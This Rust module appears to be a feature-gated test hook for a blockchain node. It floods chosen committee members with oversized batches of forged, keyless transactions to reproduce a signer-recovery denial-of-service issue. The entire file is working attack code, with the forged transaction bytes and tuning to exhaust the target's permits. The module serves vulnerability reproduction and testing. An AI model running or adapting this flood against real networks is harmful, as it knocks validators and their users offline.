//! Test-only direct-submit flood hook.
//!
//! Compiled only with the `submit-flood-hook` cargo feature, so a normal build never contains it.
//! When armed by environment the node sends maximal [`WorkerRequest::SubmitTxns`] requests of
//! forged transactions to chosen committee members, through the production
//! [`WorkerNetworkHandle::submit_txns`] path, to reproduce on a live network the issue where any
//! peer can make a node recover signers for an unbounded number of forwarded entries.
//!
//! Each entry is a 10-byte legacy transaction with every field empty, v=27, r=1, s=1. It needs no
//! key: signer recovery succeeds and yields some address with no funds, then pool admission
//! rejects it on a stateless check (gas limit 0 is below intrinsic gas), so the attacker pays no
//! gas. About 190,000 copies fill one request under the 2 MiB message cap, and snappy compresses
//! the repeats to about 100 KB on the wire.
//!
//! Environment:
//! - `RL_SUBMIT_FLOOD=1` arms the flood. Unset, the node behaves normally.
//! - `RL_SUBMIT_TARGET_ADDRS=<a,b>` lists the execution addresses (lowercase hex) of the committee
//!   members to flood.
//! - `RL_SUBMIT_TRIGGER=<path>` is a switch prefix: the flood on a target runs only while the file
//!   `<path>-<target address>` exists, so a script controls the phases.
//! - `RL_SUBMIT_CONCURRENCY=<n>` is the number of requests kept in flight per target (default 16,
//!   the receiver's node-wide permit count).

use super::{message::WorkerRequest, WorkerNetworkHandle};
use rayls_consensus_network::{error::NetworkError, OutboundFailure};
use rayls_infrastructure_types::{encode, Address, BlsPublicKey, Bytes, TaskSpawner};
use std::{
    io::Write as _,
    path::PathBuf,
    sync::{
        atomic::{AtomicU64, Ordering},
        Arc,
    },
    time::Duration,
};
use tracing::{info, warn};

/// The forged entry: legacy transaction, all fields empty, v=27, r=1, s=1.
const FORGED_TX: [u8; 10] = [0xc9, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x1b, 0x01, 0x01];

/// Forged entries per request: fills one request just under the 2 MiB message cap.
const ENTRIES_PER_REQUEST: usize = 190_000;

/// Outcome counters shared by every flood task of this node.
#[derive(Debug, Default)]
struct Counters {
    /// Requests the target acknowledged.
    ok: AtomicU64,
    /// Requests the target shed because all its submit permits were taken.
    shed: AtomicU64,
    /// Requests that got no answer within this node's libp2p request timeout (10 s).
    timed_out: AtomicU64,
    /// Requests whose stream the target closed without an answer, as it does when its own 10 s
    /// request timeout fires first.
    dropped: AtomicU64,
    /// Requests that failed for any other reason (connection refused or closed, unknown peer).
    failed: AtomicU64,
}

/// Arm the flood from environment and spawn its tasks. Does nothing unless `RL_SUBMIT_FLOOD=1`.
///
/// `committee` maps each member's execution address to its BLS key. The worker network is
/// respawned on each epoch, so this runs once per epoch on that epoch's live handle.
pub(crate) fn maybe_spawn(
    handle: &WorkerNetworkHandle,
    spawner: &TaskSpawner,
    committee: Vec<(Address, BlsPublicKey)>,
) {
    if std::env::var("RL_SUBMIT_FLOOD").ok().as_deref() != Some("1") {
        return;
    }
    let wanted: Vec<String> = std::env::var("RL_SUBMIT_TARGET_ADDRS")
        .unwrap_or_default()
        .split(',')
        .map(|s| s.trim().to_lowercase())
        .filter(|s| !s.is_empty())
        .collect();
    let Ok(trigger) = std::env::var("RL_SUBMIT_TRIGGER") else {
        warn!(target: "worker::submit_flood", "RL_SUBMIT_FLOOD set but RL_SUBMIT_TRIGGER missing; not flooding");
        return;
    };
    let concurrency: usize =
        std::env::var("RL_SUBMIT_CONCURRENCY").ok().and_then(|v| v.parse().ok()).unwrap_or(16);
    let targets: Vec<_> =
        committee.into_iter().filter(|(addr, _)| wanted.contains(&format!("{addr:#x}"))).collect();

    let txs = vec![Bytes::from_static(&FORGED_TX); ENTRIES_PER_REQUEST];
    let request = encode(&WorkerRequest::SubmitTxns { transactions: txs.clone() });
    // the codec writes a 4-byte length prefix, then the snappy-framed body
    let mut framed = snap::write::FrameEncoder::new(Vec::new());
    let wire_bytes = framed
        .write_all(&request)
        .ok()
        .and_then(|()| framed.into_inner().ok())
        .map_or(0, |body| body.len() + 4);
    info!(target: "worker::submit_flood",
        targets = targets.len(), concurrency, entries = txs.len(),
        request_bytes = request.len(), wire_bytes, %trigger,
        "SUBMIT FLOOD armed");

    let counters = Arc::new(Counters::default());
    for (addr, bls) in targets {
        let switch = PathBuf::from(format!("{trigger}-{addr:#x}"));
        for _ in 0..concurrency {
            let (handle, txs, switch, counters) =
                (handle.clone(), txs.clone(), switch.clone(), counters.clone());
            spawner.spawn_task("submit-flood", async move {
                loop {
                    if !switch.exists() {
                        tokio::time::sleep(Duration::from_millis(500)).await;
                        continue;
                    }
                    // The receiver's libp2p request timeout (10 s) ends a request well before this.
                    match handle.submit_txns(bls, txs.clone(), Duration::from_secs(30)).await {
                        Ok(_) => {
                            counters.ok.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(NetworkError::RPCError(e)) if e.contains("submit backlog") => {
                            counters.shed.fetch_add(1, Ordering::Relaxed);
                            tokio::time::sleep(Duration::from_millis(200)).await;
                        }
                        Err(NetworkError::Outbound(OutboundFailure::Timeout)) => {
                            counters.timed_out.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(NetworkError::Outbound(OutboundFailure::Io(e)))
                            if e.kind() == std::io::ErrorKind::UnexpectedEof =>
                        {
                            counters.dropped.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(e) => {
                            if counters.failed.fetch_add(1, Ordering::Relaxed) % 100 == 0 {
                                warn!(target: "worker::submit_flood", %addr, %e, "submit flood request failed");
                            }
                            tokio::time::sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            });
        }
    }
    spawner.spawn_task("submit-flood-progress", async move {
        loop {
            tokio::time::sleep(Duration::from_secs(10)).await;
            info!(target: "worker::submit_flood",
                ok = counters.ok.load(Ordering::Relaxed),
                shed = counters.shed.load(Ordering::Relaxed),
                timed_out = counters.timed_out.load(Ordering::Relaxed),
                dropped = counters.dropped.load(Ordering::Relaxed),
                failed = counters.failed.load(Ordering::Relaxed),
                wire_bytes,
                "SUBMIT FLOOD progress");
        }
    });
}
